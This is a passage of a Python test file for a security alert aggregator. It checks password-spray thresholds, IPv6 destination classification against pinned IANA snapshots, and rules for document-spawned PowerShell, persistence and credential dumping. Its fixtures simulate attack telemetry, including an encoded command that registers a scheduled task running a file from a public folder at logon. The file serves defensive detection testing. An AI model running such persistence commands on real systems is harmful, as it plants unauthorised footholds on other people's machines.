    not independent of it ("same behaviour root PI:p2") - decisions read every root, never only the primary one."""
    props = [G("p1", "p2", labels=["obfuscated_command"]), G("p2", labels=["obfuscated_command"], gid="G:z")]
    res, c, a = run(_two_starts(hidden_second=True), props)
    u12 = next(i for i in a.of_kind("U") if i.group_id == "G:p1+p2")
    assert u12.root == R1 and u12.unexplained_reason == f"an uncovered red flag sits on its root {R2}"
    pd = next(p for p in a.m.pairs if {p.a, p.b} == {u12.indicator_id, next(i for i in a.of_kind("U") if i.group_id == "G:z").indicator_id})
    assert pd.status == "not_independent" and pd.reason == f"same behaviour root {R2}"
    ref = a.model_dump(mode="json")
    rnd = random.Random(5)
    evs = _two_starts(hidden_second=True)
    for _ in range(6):
        rnd.shuffle(evs)
        rnd.shuffle(props)
        assert run(evs, props)[2].model_dump(mode="json") == ref


# =========================================================================== D-6 / Q8
def _spray(prefix, start, n=10):
    return [auth_fail(f"{prefix}{i}", t(start + i * 20), user=f"user{i % 5}") for i in range(n)]


def test_spray_anchor_and_threshold_are_per_instance():
    """D-6: two spray bursts > 10 min apart; the anchor proposal holds burst-1 records only -> exactly ONE P1-spray (burst 1),
    supported at instance level; anchor records outside every instance -> no P1-spray and the label is unsupported; a failed
    call anchors nothing; 9 failures over 5 accounts are below threshold."""
    f = _spray("s", 0) + _spray("z", 3600)
    a = run(f, [G("s0", "s5", labels=["brute_force_authentication"])])[2]
    (sp,) = a.of_kind("P1-spray")
    assert set(sp.record_uids) == {x.event_uid for x in f[:10]} and a.unsupported_label_count == 0
    assert [d.basis for d in a.label_decisions if d.bi_id.startswith("spray:")] == ["spray_instance"]
    lone = auth_fail("lone", t(7200), user="user0")
    a = run(f + [lone], [G("lone", labels=["brute_force_authentication"])])[2]
    assert a.of_kind("P1-spray") == [] and a.unsupported_label_count == 1
    assert run(f, [G("s0", "s5", labels=["brute_force_authentication"], valid=False)])[2].of_kind("P1-spray") == []
    nine = [auth_fail(f"n{i}", t(i * 20), user=f"user{i % 5}") for i in range(9)]
    assert run(nine, [G("n0", "n5", labels=["brute_force_authentication"])])[2].of_kind("P1-spray") == []


def test_single_key_p1_unchanged():
    """Q8: single-key P1 keeps its per-BI anchoring and frozen thresholds (rows 2a, 2c, 3a)."""
    a = ROWS["2a"]().run()[2]
    assert kinds(a) == ["P1"] and len(a.of_kind("P1")[0].record_uids) == 12 and not any(d.basis == "spray_instance" for d in a.label_decisions)
    assert kinds(ROWS["2c"]().run()[2]) == ["U-bruteforce"] and kinds(ROWS["3a"]().run()[2]) == ["P1", "P1S"]


# =========================================================================== F-5: destination classification (Q5, AMB-1..3, U-1, U-3)
IANA_DIR = ROOT / "evaluation/reference/iana_ipv6_20261214"
IANA_NS = "{http://www.iana.org/assignments}"
IANA_PINNED = {   # file: (sha256, registry <updated>, records, bytes, official URL) - pinned here independently of agg.py
    "ipv6-address-space.xml": ("15481d1e549b481f3bd0321c5cd2c0327a00cbd3d5a6fc35fc7b53b51e70b1cb", "2025-10-23", 20, 6956,
                               "https://www.iana.org/assignments/ipv6-address-space/ipv6-address-space.xml"),
    "ipv6-unicast-address-assignments.xml": ("22f9a545e020ea6b9adea9ea0276f3157e32c838682459a45bfe7760de0aefc3", "2025-10-10", 51, 16013,
                                             "https://www.iana.org/assignments/ipv6-unicast-address-assignments/ipv6-unicast-address-assignments.xml"),
    "iana-ipv6-special-registry.xml": ("660acf0201b462b8d820605ba1cb20c4ed216acd883ee4a55a17453d73d4c3aa", "2025-10-09", 25, 13447,
                                       "https://www.iana.org/assignments/iana-ipv6-special-registry/iana-ipv6-special-registry.xml")}
IANA_TABLE_DIGEST = "aa86da35cf42cb6ff94aad524f916932b643f5f5f9ef7574c25f6703ec6d94f0"
RIRS = {"AFRINIC", "APNIC", "ARIN", "LACNIC", "RIPE NCC"}
APPROVED_NON_PUBLIC = ["::/128", "::1/128", "64:ff9b:1::/48", "100::/64", "fc00::/7", "fe80::/10", "fec0::/10", "ff00::/8",
                       "2001:db8::/32", "3fff::/20"]
APPROVED_EMBEDDED = ["::ffff:0:0/96", "64:ff9b::/96"]


def _iana(name):
    raw = (IANA_DIR / name).read_bytes()
    assert hashlib.sha256(raw).hexdigest() == IANA_PINNED[name][0], name             # verified BEFORE any parsing
    return ET.fromstring(raw)


def _txt(el, tag):
    x = el.find(IANA_NS + tag)
    return "" if x is None else "".join(x.itertext()).strip()


def _flag(v):
    v = v.split()[0] if v.split() else ""
    return v if v in ("True", "False", "N/A") else "not established"


def _derive_ipv6_registry():
    """Independent re-derivation of the classification table from the raw IANA XML (fields: prefix/description; prefix/description/
    status; address/destination/global) + the approved overlays; longest prefix, ties by source rank."""
    rank = {"approved:Q5/AMB-3": 0, "approved:Q5": 0, "iana-ipv6-special-registry": 1, "ipv6-unicast-address-assignments": 2,
            "ipv6-address-space": 3}
    cand = [(_txt(r, "prefix"), "unknown", "ipv6-address-space") for r in _iana("ipv6-address-space.xml").iter(IANA_NS + "record")]
    for r in _iana("ipv6-unicast-address-assignments.xml").iter(IANA_NS + "record"):
        ok = _txt(r, "status") == "ALLOCATED" and _txt(r, "description") in RIRS
        cand.append((_txt(r, "prefix"), "public" if ok else "unknown", "ipv6-unicast-address-assignments"))
    for r in _iana("iana-ipv6-special-registry.xml").iter(IANA_NS + "record"):
        ok = _flag(_txt(r, "global")) == "True" and _flag(_txt(r, "destination")) == "True"
        cand.append((_txt(r, "address").split()[0], "public" if ok else "unknown", "iana-ipv6-special-registry"))
    cand += [(p, "non_public", "approved:Q5/AMB-3") for p in APPROVED_NON_PUBLIC]
    cand += [(p, "embedded_ipv4", "approved:Q5") for p in APPROVED_EMBEDDED]
    best: dict = {}
    for p, cls, src in cand:
        n = ipaddress.ip_network(p)
        if n not in best or rank[src] < rank[best[n][1]]:
            best[n] = (cls, src)
    return [(str(n), cls, src) for n, (cls, src) in sorted(best.items(), key=lambda kv: (kv[0].network_address, kv[0].prefixlen))]


def test_iana_snapshot_raw_files_are_pinned():
    """T-1 / U-1: the three raw registry files are present byte-for-byte (SHA-256 and size), as recorded in agg.py."""
    src = agg.IPV6_REGISTRY_SNAPSHOT["sources"]
    assert sorted(p.name for p in IANA_DIR.iterdir()) == sorted(IANA_PINNED)
    for name, (h, _upd, _n, size, url) in IANA_PINNED.items():
        raw = (IANA_DIR / name).read_bytes()
        meta = next(v for v in src.values() if v["file"] == name)
        assert hashlib.sha256(raw).hexdigest() == h == meta["sha256"] and len(raw) == size == meta["bytes"] and meta["url"] == url


def test_iana_snapshot_registry_metadata():
    snap = agg.IPV6_REGISTRY_SNAPSHOT
    assert snap["version"] == agg.IPV6_REGISTRY_VERSION == "AEGIS-IPV6-REG-1" and snap["retrieved_utc"]["start"].startswith("2026-12-14")
    assert snap["reference_dir"] == "evaluation/reference/iana_ipv6_20261214" and snap["entries"] == 91
    for name, (_h, updated, n, _size, url) in IANA_PINNED.items():
        root = _iana(name)
        assert _txt(root, "updated") == updated and len(list(root.iter(IANA_NS + "record"))) == n
        meta = next(v for v in snap["sources"].values() if v["file"] == name)
        assert meta["updated"] == updated and meta["records"] == n and url.startswith("https://www.iana.org/assignments/")


def test_iana_snapshot_rederives_the_classification_table():
    derived = _derive_ipv6_registry()
    assert derived == [tuple(e) for e in agg.IPV6_REGISTRY_ENTRIES]
    assert len(derived) == 91 and {c: sum(1 for e in derived if e[1] == c) for c in ("public", "non_public", "unknown", "embedded_ipv4")} == {
        "public": 42, "non_public": 10, "unknown": 37, "embedded_ipv4": 2}
    digest = hashlib.sha256(json.dumps([list(e) for e in derived], separators=(",", ":")).encode("utf-8")).hexdigest()
    assert digest == IANA_TABLE_DIGEST == agg.IPV6_REGISTRY_DIGEST == agg.IPV6_REGISTRY_SNAPSHOT["entries_sha256"]


def test_ipv6_registry_structure():
    top = [ipaddress.ip_network(_txt(r, "prefix")) for r in _iana("ipv6-address-space.xml").iter(IANA_NS + "record")]
    assert sum(n.num_addresses for n in top) == 2 ** 128 and not any(a.overlaps(b) for i, a in enumerate(top) for b in top[i + 1:])
    nets = [ipaddress.ip_network(p) for p, _c, _s in agg.IPV6_REGISTRY_ENTRIES]
    assert len(set(nets)) == len(nets) == 91                                          # no conflicting equal-prefix entries
    special = {_txt(r, "address").split()[0]: r for r in _iana("iana-ipv6-special-registry.xml").iter(IANA_NS + "record")}
    unicast = {_txt(r, "prefix"): r for r in _iana("ipv6-unicast-address-assignments.xml").iter(IANA_NS + "record")}
    for p, cls, src in agg.IPV6_REGISTRY_ENTRIES:
        if cls != "public":
            continue
        if src == "iana-ipv6-special-registry":
            r = special[p]
            assert _flag(_txt(r, "global")) == "True" and _flag(_txt(r, "destination")) == "True", p
        else:
            r = unicast[p]
            assert src == "ipv6-unicast-address-assignments" and _txt(r, "status") == "ALLOCATED" and _txt(r, "description") in RIRS, p
    entries = {p: cls for p, cls, _s in agg.IPV6_REGISTRY_ENTRIES}
    assert all(entries[str(ipaddress.ip_network(p))] == "non_public" for p in APPROVED_NON_PUBLIC)
    assert all(entries[str(ipaddress.ip_network(p))] == "embedded_ipv4" for p in APPROVED_EMBEDDED)


IPV6_CASES = [(x, "public") for x in ("2001:4860:4860::8888", "2620:4f:8000::1", "2400:cb00::1", "2410::1", "2630::1", "2a00:1450::1",
                                      "2a10::1", "2c0f:f000::1", "2001:1::1", "2001:1::2", "2001:1::3", "2001:3::1", "2001:4:112::1",
                                      "2001:20::1", "2001:30::1", "::ffff:198.51.100.7", "64:ff9b::c633:6407")] + \
             [(x, "non_public") for x in ("::", "::1", "fe80::1", "fe80::1%eth0", "fd12:3456::1", "ff02::1", "ff0e::1", "::ffff:10.0.0.5",
                                          "64:ff9b::a00:5", "64:ff9b:1::1", "100::1", "2001:db8::1", "3fff::1")] + \
             [(x, "unknown") for x in ("100:0:0:1::1", "2001:0:4136::1", "2001:2::1", "2001:4::1", "2001:10::1", "2002:c633:6407::1",
                                       "2004::1", "2d00::1", "2e00::1", "3000::1", "3f00::1", "3f80::1", "3ffe::1", "3fff:1000::1",
                                       "4000::1", "5f00::1")]


@pytest.mark.parametrize("addr,cls", IPV6_CASES)
def test_classify_destination_registry_cases(addr, cls):
    """Longest-prefix behaviour, e.g. 2001:db8::1 is non_public although inside APNIC 2001:c00::/23; 2001:1::3 and 2001:30::1 are
    public (Globally Reachable True); 100:0:0:1::1 (False) and reserved 3f00::/9 are unknown."""
    assert agg.classify_destination(addr) == cls and agg.is_public(addr) is (cls == "public")


@pytest.mark.parametrize("value", ["999.1.1.1", "010.0.0.1", "cdn.example.net", "[2001:db8::1]", " ", "", None, "1.2.3", "2001:::1"])
def test_classify_destination_malformed_is_unknown(value):
    assert agg.classify_destination(value) == "unknown" and not agg.is_public(value)


LEGACY_NETS = ("0.0.0.0/8", "10.0.0.0/8", "100.64.0.0/10", "127.0.0.0/8", "169.254.0.0/16", "172.16.0.0/12", "192.168.0.0/16",
               "224.0.0.0/4", "240.0.0.0/4")


def _legacy_is_public(ip):
    """Reference copy of the pre-correction IPv4 rule (AI-10 before F-5)."""
    try:
        a = ipaddress.IPv4Address(str(ip).strip())
    except (ipaddress.AddressValueError, ValueError):
        return False
    return not any(a in ipaddress.ip_network(n) for n in LEGACY_NETS)


def _ipv4_edges():
    out = ["198.51.100.7", "203.0.113.9", "192.0.2.1", "8.8.8.8", "255.255.255.255", "1.1.1.1", " 198.51.100.7 "]
    for n in map(ipaddress.ip_network, LEGACY_NETS):
        out += [str(n.network_address), str(n.broadcast_address)]
        if int(n.network_address) > 0:
            out.append(str(n.network_address - 1))
        if int(n.broadcast_address) < 2 ** 32 - 1:
            out.append(str(n.broadcast_address + 1))
    return out


@pytest.mark.parametrize("addr", _ipv4_edges())
def test_is_public_ipv4_matches_legacy_rule(addr):
    assert agg.is_public(addr) is _legacy_is_public(addr) and agg.classify_destination(addr) in ("public", "non_public")


def test_unknown_destination_materiality():
    """AMB-2: an unknown destination never creates RF4 or P3; it is always a limitation, and a benign blocker only when a public
    classification would raise an uncovered RF4 or form P3."""
    enc_p = proc("p", parent=EXPLORER, user="CORP\\mlee", cmd=enc("Get-Process"))
    a = run([enc_p, net("n", t(2), "{p}", "2004::1"), inventory("i1")])[2]
    assert not a.red_flags and "destination_unclassified" in _lims(a) and _blk(a, "uncovered RF4") and a.verdict == "insufficient_evidence"
    a = run([_benign_proc(), net("n", t(2), "{p}", "2004::1", image=r"C:\Windows\System32\notepad.exe"), inventory("i1")])[2]
    assert "destination_unclassified" in _lims(a) and not _blk(a, "unclassifiable") and a.benign_route == "V3b"
    child = proc("c", image=PS, parent=WORD, user="CORP\\bob", cmd="powershell.exe -c Get-Date", ppid=3100)
    a = run([child, net("cn", t(30), "{c}", "3f00::1")], [G("c", labels=["malicious_document_execution"])])[2]
    assert not a.of_kind("P3") and _blk(a, "form P3")
    a = run([child, net("cn", t(30), "{c}", "2001:4860:4860::8888")], [G("c", labels=["malicious_document_execution"])])[2]
    assert a.of_kind("P3") and "destination_unclassified" not in _lims(a)
    res, c, a = run(BASE_FULL() + [net("n", t(2), "{p}", "cdn.example.net")], [G_AU()])
    assert "RF4" not in {r.rf for r in a.red_flags} and _blk(a, "uncovered RF4") and a.verdict != "benign"


def test_public_ipv6_destination_raises_rf4():
    enc_p = proc("p", parent=EXPLORER, user="CORP\\mlee", cmd=enc("Get-Process"))
    a = run([enc_p, net("n", t(2), "{p}", "2001:4860:4860::8888"), inventory("i1")])[2]
    assert [r.rf for r in a.red_flags] == ["RF4"] and a.red_flags[0].root == "PI:guid|adm05|{p}" and a.verdict == "insufficient_evidence"
    a = run([enc_p, net("n", t(2), "{p}", "2001:db8::1"), inventory("i1")])[2]
    assert not a.red_flags and not a.visibility_limitations and a.benign_route == "V3b"


# =========================================================================== F-9: surviving audit mutations X3-X6, X10
def test_v3b_blocked_by_not_fully_decodable_command():
    """X3 / §5.7 V3b: a truncated encoded command blocks V3b (limitation); the decodable control is V3b."""
    trunc = proc("p", parent=EXPLORER, user="CORP\\mlee", cmd=enc("$s='AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA'")[:-5])
    a = run([trunc, inventory("i1")])[2]
    assert "not_fully_decodable_command" in _lims(a) and a.verdict == "insufficient_evidence" and _blk(a, "not fully decodable")
    assert run([proc("p", parent=EXPLORER, user="CORP\\mlee", cmd=enc("Get-Process")), inventory("i1")])[2].benign_route == "V3b"


@pytest.mark.parametrize("path,rf5", [(r"C:\Program Files\Vendor\a.exe", False), (r"C:\Users\Public\a.exe", True),
                                      (r"C:\ProgramData\Vendor\a.exe", True)])
def test_rf5_needs_a_user_writable_path(path, rf5):
    """X4 / §5.5 RF5, AI-11."""
    a = run([proc("p", parent=EXPLORER, user="CORP\\mlee", cmd="setup.exe /q"), write("w", t(2), "{p}", path)])[2]
    assert ("RF5" in {r.rf for r in a.red_flags}) is rf5


@pytest.mark.parametrize("sec,p3", [(30, True), (360, False)])
def test_p3_public_connection_window(sec, p3):
    """X5 / §5.4 P3: the child's public connection counts only within 5 min."""
    evs = [proc("c", image=PS, parent=WORD, user="CORP\\bob", cmd="powershell.exe -c Get-Date", ppid=3100), net("cn", t(sec), "{c}", "203.0.113.50")]
    a = run(evs, [G("c", labels=["malicious_document_execution"])])[2]
    assert bool(a.of_kind("P3")) is p3 and (kinds(a) == ["P3"] if p3 else kinds(a) == ["U"])


def test_defective_non_change_context_record_blocks_benign():
    """X6 / AI-12: row 6a plus a telemetry inventory without `present` (defective non-change context) -> V4, defect reported."""
    inv = ev("iv", T0, hostname="adm05", provider="AEGIS-collector", category="telemetry_inventory",
             metadata={"inventory_start": "2026-03-16T00:00:00Z", "inventory_end": "2026-03-17T00:00:00Z"})
    base = ROWS["6a"]()
    assert base.run()[2].benign_route == "V3a"
    a = Scenario(base.events + [inv], base.proposals).run()[2]
    assert a.context_defects == ["c:iv"] and a.verdict == "insufficient_evidence"


@pytest.mark.parametrize("mins,p4", [(29, True), (31, False)])
def test_p4_needs_persistence_within_30_minutes(mins, p4):
    """X10 / §5.4 P4."""
    pa = proc("pa", parent=EXPLORER, user="CORP\\mlee",
              cmd=enc("Start-Process schtasks -ArgumentList '/create /tn Updater /tr C:\\Users\\Public\\u.exe /sc onlogon'"))
    pb = proc("pb", ts=t(mins * 60 - 1), pid=8800, image=r"C:\Windows\System32\schtasks.exe", parent=PS, ppid=7120, user="CORP\\mlee", cmd=SCHT)
    a = run([pa, pb, task("tk", t(mins * 60), "\\Updater")], row_14a().proposals)[2]
    assert bool(a.of_kind("P4")) is p4 and (a.verdict == "malicious") is p4


# =========================================================================== F-9: frozen Path phrases and matrix rules -> AGG facts
def _live(a):
    return [i for i in a.indicators if not i.explained and i.subsumed_by is None]


def _mk(a):
    return sorted(x.split(":")[0] for x in a.m.constituents)


def _single_u(res, c, a):
    assert not a.m.established and any(i.tier == "U" for i in _live(a)) and not any(p.independent for p in a.m.pairs)


def _s1_bases(a):
    return {b for i in a.of_kind("S1") for b in i.s1_bases}


COMP_ONLY = {"download-linked attempted", "download-linked confirmed", "download-linked probable",
             "download-linked probable over the S1 attempted path", "follow-on without validated dump", "unrelated download"}
# F2: phrases that mix an AGG fact with a COMP-1.5 fact. The PATH_FACTS checker verifies ONLY the AGG part; the COMP part (an
# activity state, a session or extraction linkage) is owned by COMP-1.5 and is never counted as verified here.
COMP_PARTS = {
    "SP alone + execution observed": "execution observed (§5.8 activity state of the downloaded content; R-5)",
    "P1S + follow-on": "the follow-on's linkage to the P1S logon session (§5.8 P1S confirmed)",
    "S1 + validated dump + follow-on": "the follow-on's attribution to the extraction (§5.8 S1 confirmed, F-3)",
}
PAIR_PATH_RULES = ("two_independent_contributing", "contributing_plus_rf")
FROZEN_T2_VISIBILITY = {"telemetry_gap", "not_fully_decodable_command", "reference_data_not_covering", "context_defect"}
ROW_LIMITATIONS = {"4b": {"not_fully_decodable_command", "telemetry_gap"}, "10": {"telemetry_gap"}}   # frozen row descriptions


def _p(*checks):
    def run_all(res, c, a):
        for chk in checks:
            chk(res, c, a)
    return run_all


def _f(pred, what):
    def chk(res, c, a):
        assert pred(res, c, a), what
    return chk


M = lambda rule: _f(lambda r, c, a: a.m.rule == rule, f"M rule {rule}")                            # noqa: E731
NO_M = _f(lambda r, c, a: not a.m.established, "no M")
LIVE_SP = _f(lambda r, c, a: any(i.tier == "SP" for i in _live(a)), "an unexplained SP")


def _single_paths(a, kind):
    return [p for p in a.m.paths if p.rule in ("unexplained_S", "unexplained_M_pattern") and p.constituent_kinds == [kind]]


def _pattern_path(kind):
    """F2: the pattern is an UNEXPLAINED, unsubsumed M path of its own in m.paths - not merely present."""
    return _f(lambda r, c, a: _single_paths(a, kind) and all(
        not a.indicator(p.constituents[0]).explained and a.indicator(p.constituents[0]).subsumed_by is None
        for p in _single_paths(a, kind)), f"an unexplained {kind} M path")


def _sp_pair_paths(a):
    return [p for p in a.m.paths if p.rule in PAIR_PATH_RULES and p.independence.status == "independent"
            and {"P2", "P3"} & set(p.constituent_kinds)]


SP_CORROBORATED = _f(lambda r, c, a: a.m.established and _sp_pair_paths(a) and all(
    not a.indicator(p.constituents[[k in ("P2", "P3") for k in p.constituent_kinds].index(True)]).explained
    for p in _sp_pair_paths(a)), "an unexplained SP in an INDEPENDENT pair path of m.paths (AGG's own decision)")


def _agg_view(a):
    """The AGG facts F2 compares between rows 9f and 9a."""
    return (a.verdict, a.verdict_rule, a.benign_route, a.m.model_dump(), [i.model_dump() for i in a.indicators],
            [r.model_dump() for r in a.red_flags], [v.model_dump() for v in a.visibility_limitations], a.unsupported_label_count,
            a.unevaluable_label_count)


def _execution_observed_agg_part(res, c, a):
    """F2 / row 9f - the AGG part of "SP alone + execution observed" (the activity state itself is COMP's, COMP_PARTS):
    (1) the live SP is a P2; (2) observing the execution changes no AGG fact against row 9a; (3) the execution record exists:
    an attributed process start, a CI-8 descendant of the P2's stager, whose script argument is the downloaded path."""
    sps = [i for i in _live(a) if i.tier == "SP"]
    assert [i.kind for i in sps] == ["P2"], [i.kind for i in sps]
    res9a, _c9a, a9a = ROWS["9a"]().run()
    assert _agg_view(a) == _agg_view(a9a)
    stager = sps[0].roots[0].removeprefix("PI:")
    execs = [u for u, rec in res.records.items() if u not in res9a.records and rec.command_line
             and re.search(r"-file\s+" + re.escape(INV) + r"(\s|$)", rec.command_line, re.I)]
    assert execs, "no process start runs the downloaded path"
    for u in execs:
        pk = res.process_identity[u]
        assert pk.anchored and pk.key in descendants(stager, res) and pk.key != stager, u
    assert not [i for i in a.indicators if set(i.record_uids) & set(execs)]
PATH_FACTS = {
    "EDR-dependent": _f(lambda r, c, a: any(i.edr_dependent for i in a.indicators), "an EDR-dependent indicator"),
    "P1-only": _p(M("unexplained_M_pattern"), _f(lambda r, c, a: kinds(a) == ["P1"], "P1 only")),
    "P1-only (spray)": _p(M("unexplained_M_pattern"), _f(lambda r, c, a: kinds(a) == ["P1-spray"], "P1-spray only")),
    "P1S": _p(M("unexplained_M_pattern"), _pattern_path("P1S")),
    "P1S + follow-on": _p(M("unexplained_M_pattern"), _pattern_path("P1S"),        # COMP_PARTS: the session linkage is COMP's
                          _f(lambda r, c, a: any(i.kind == "U" for i in _live(a)), "an unexplained U (the follow-on indicator)")),
    "P4": _p(M("unexplained_M_pattern"), _pattern_path("P4")),
    "PARTIAL": _f(lambda r, c, a: any(cv.result == "PARTIAL" for cv in c.coverage) and not any(i.explained for i in a.indicators),
                  "PARTIAL coverage explains nothing"),
    "PARTIAL has no effect": _f(lambda r, c, a: any(cv.result == "PARTIAL" for cv in c.coverage) and a.m.established, "PARTIAL + M"),
    "RF without M": _p(NO_M, _f(lambda r, c, a: a.uncovered_rf(), "an uncovered RF")),
    "S1 + validated dump": _p(M("unexplained_S"), _f(lambda r, c, a: {"b", "c"} <= _s1_bases(a), "S1 bases b + c")),
    "S1 + validated dump + follow-on": _p(M("unexplained_S"), _f(lambda r, c, a: {"b", "c"} <= _s1_bases(a) and any(  # COMP_PARTS
        i.kind == "U" for i in _live(a)), "b + c + an unexplained U (its attribution to the extraction is COMP's)")),
    "S1 access-only": _p(M("unexplained_S"), _f(lambda r, c, a: _s1_bases(a) == {"b"} and all(
        i.s1_allow_list == "unavailable" for i in a.of_kind("S1")), "S1 basis b only, allow-list NOT verified")),
    "S1 access-only (dump not validated)": _p(M("unexplained_S"), _f(lambda r, c, a: _s1_bases(a) == {"b"} and any(
        d.label == "credential_dumping" and not d.supported and d.bi_id.startswith("file_write") for d in a.label_decisions), "no c")),
    "S1 command-only": _p(M("unexplained_S"), _f(lambda r, c, a: _s1_bases(a) == {"a"}, "S1 basis a only")),
    "S1 on case-3 activity": _f(lambda r, c, a: a.verdict_rule == "V2" and a.of_kind("S1")[0].case3_linked_to, "S1 case-3 -> V2"),
    "S2": _p(M("unexplained_S"), _f(lambda r, c, a: a.of_kind("S2") and not a.of_kind("S2")[0].explained, "unexplained S2")),
    "S2 + SP": _p(M("unexplained_S"), _f(lambda r, c, a: a.of_kind("S2") and a.of_kind("P2"), "S2 and P2")),
    "S2 on content + SP": _f(lambda r, c, a: a.of_kind("S2")[0].known_malicious_content and a.of_kind("P2"), "content S2 and P2"),
    "SP + corroboration": SP_CORROBORATED,
    "SP alone": _p(NO_M, LIVE_SP),
    "SP alone + execution observed": _p(NO_M, LIVE_SP, _execution_observed_agg_part),   # COMP_PARTS: the state is COMP's
    "U + RF": M("contributing_plus_rf"),
    "U + U": _p(M("two_independent_contributing"), _f(lambda r, c, a: _mk(a) == ["U", "U"], "two local U")),
    "U + corroboration": _p(M("two_independent_contributing"), _f(lambda r, c, a: "U" in _mk(a), "a local U in M")),
    "V2 case-3": _f(lambda r, c, a: a.verdict_rule == "V2" and a.m.case3_linked, "V2 on case-3 activity"),
    "V3a explained": _f(lambda r, c, a: a.benign_route == "V3a" and all(i.explained for i in a.indicators if i.subsumed_by is None), "V3a"),
    "V3a mitigated": _f(lambda r, c, a: a.benign_route == "V3a" and any(
        any("vendor_list_mitigates" in e for e in i.explanation) for i in a.indicators), "V3a by a vendor list"),
    "V3b": _f(lambda r, c, a: a.benign_route == "V3b", "V3b"),
    "circular TI is low": _f(lambda r, c, a: any(x.tier == "low" for x in c.ti) and not [
        i for i in a.indicators if i.evidence_provenance == "external"], "circular TI recorded low only"),
    "local activity explained": _f(lambda r, c, a: all(i.explained for i in a.indicators if i.evidence_provenance == "local"), "local explained"),
    "no V3b": _f(lambda r, c, a: a.benign_route is None and _blk(a, "V3b") or _blk(a, "inventory"), "V3b blocked"),
    "proxy unattributed": _f(lambda r, c, a: r.unattributed_proxy, "an unattributed proxy record"),
    "signature-dependent": _f(lambda r, c, a: any(any("vendor_list_mitigates" in e for e in i.explanation) for i in a.indicators),
                              "mitigation through a signature-checked vendor list"),
    "single U": _single_u,
    "single U (I-3) + uncovered RF": _p(_single_u, _f(lambda r, c, a: any(
        x.suppressed_by and "I-3" in x.suppressed_by for x in a.red_flags) and a.uncovered_rf(), "I-3 suppression + uncovered RF")),
    "single U (I-4)": _p(_single_u, _f(lambda r, c, a: [len(i.ti_record_uids) for i in a.indicators if i.evidence_provenance == "external"] == [2],
                                       "one TI unit with two matches")),
    "single U (entailed)": _p(_single_u, _f(lambda r, c, a: len({i.root for i in a.of_kind("U")}) == 1, "entailed U share one root")),
    "single U + context defect": _p(_single_u, _f(lambda r, c, a: a.context_defects, "context defect")),
    "single U + visibility limitation": _p(_single_u, _f(lambda r, c, a: a.visibility_limitations and _lims(a) <= FROZEN_T2_VISIBILITY,
                                                         "only limitation kinds the frozen T2 clause names (exact set: ROW_LIMITATIONS)")),
    "untied hash is no match": _f(lambda r, c, a: not [i for i in a.indicators if i.evidence_provenance == "external"], "no TI unit"),
    "unverified TI": _p(NO_M, _f(lambda r, c, a: kinds(a) == ["TI-unverified"], "TI-unverified only")),
    "unverified TI + visibility limitation": _p(NO_M, _f(lambda r, c, a: a.of_kind("TI-unverified") and "reference_data_not_covering" in _lims(a),
                                                         "TI-unverified + reference-data limitation")),
    "unverified TI non-contributing": _p(NO_M, _f(lambda r, c, a: a.of_kind("TI-unverified") and a.of_kind("TI-unverified")[0].tier == "non_contributing",
                                                  "non-contributing TI-unverified")),
}


def _frozen_paths():
    out = {}
    for line in DOC.splitlines():
        m = re.match(r"^\| (\d+[a-z]?) \| (.+?) \| (\w+) \| (\w+) \| (\w+) \| (.+?) \|$", line)
        if m and m.group(1) in TABLE:
            out[m.group(1)] = [p.strip() for p in m.group(6).split(";")]
    return out


FROZEN_PATHS = _frozen_paths()


def test_every_frozen_path_phrase_has_a_checker():
    phrases = {p for ps in FROZEN_PATHS.values() for p in ps}
    assert len(FROZEN_PATHS) == 61 and len(phrases) == 49
    assert phrases == set(PATH_FACTS) | COMP_ONLY and not (set(PATH_FACTS) & COMP_ONLY)


def test_path_phrase_ownership_ledger():
    """F2: every frozen phrase is AGG-owned, mixed (AGG part checked, COMP part recorded) or COMP-only; nothing COMP-owned is
    counted as verified by an AGG checker."""
    phrases = {p for ps in FROZEN_PATHS.values() for p in ps}
    ledger = {p: "COMP" if p in COMP_ONLY else "AGG+COMP" if p in COMP_PARTS else "AGG" for p in phrases}
    assert set(COMP_PARTS) <= set(PATH_FACTS) and not (set(COMP_PARTS) & COMP_ONLY)
    assert sorted(p for p, o in ledger.items() if o == "AGG+COMP") == sorted(COMP_PARTS)
    assert (sum(o == "AGG" for o in ledger.values()), sum(o == "AGG+COMP" for o in ledger.values()), len(COMP_ONLY)) == (40, 3, 6)
    rows = {r for r, ps in FROZEN_PATHS.items() for p in ps if p in COMP_PARTS}
    assert rows == {"9f", "3b", "1d"}
    assert set(ROW_LIMITATIONS) == {r for r, ps in FROZEN_PATHS.items() if "single U + visibility limitation" in ps}


@pytest.mark.parametrize("row", sorted(TABLE))
def test_every_decision_table_row_has_its_frozen_path_facts(row):
    """§5.10 Path column -> AGG facts (COMP-only phrases, and the COMP parts of COMP_PARTS phrases, are compromise facts of
    COMP-1.5 and are not asserted here)."""
    res, c, a = ROWS[row]().run()
    for phrase in FROZEN_PATHS[row]:
        if phrase not in COMP_ONLY:
            PATH_FACTS[phrase](res, c, a)
    if row in ROW_LIMITATIONS:
        assert _lims(a) == ROW_LIMITATIONS[row], (row, _lims(a))


def _bases_by_statement(statement, a):
    want = {"Sysmon 10 access only: attempted": lambda b: b == {"b"}, "command only: attempted": lambda b: b == {"a"},
            "validated dump artifact: probable": lambda b: "c" in b, "a .dmp file name is not a validated dump": lambda b: "c" not in b,
            "a follow-on without a validated dump stays attempted": lambda b: "c" not in b,
            "validated dump + attributable follow-on: confirmed": lambda b: "c" in b}
    assert want[statement](_s1_bases(a)), (statement, _s1_bases(a))


def _matrix_rows_resolved():
    out, last = [], {}
    for rule, st, case, verdict, comp, tri in MATRIX:
        st = last[rule] if st.startswith("(same") else st
        last[rule] = st
        out.append((rule, st, case, verdict))
    return out


RULE_FACTS = {
    "SP-P2": lambda st, res, c, a: a.of_kind("P2") and not a.m.established,
    "SP-P3": lambda st, res, c, a: a.of_kind("P3") and not a.m.established,
    "IND-I2": lambda st, res, c, a: a.m.rule == "two_independent_contributing" and any(
        p.rule == "I-2" and p.status == "independent" for p in a.m.pairs) and {"TI-U"} <= set(_mk(a)),
    "IND-I2a": lambda st, res, c, a: a.of_kind("TI-unverified") and not a.m.established,
    "IND-I2e": lambda st, res, c, a: not [i for i in a.indicators if i.evidence_provenance == "external"],
    "IND-I2f": lambda st, res, c, a: (not [i for i in a.indicators if i.evidence_provenance == "external"]) if st.startswith("untied")
    else a.of_kind("S2")[0].known_malicious_content,
    "IND-I3": lambda st, res, c, a: any(r.rf == "RF6" and not r.counts_for_m and "I-3" in r.suppressed_by for r in a.red_flags),
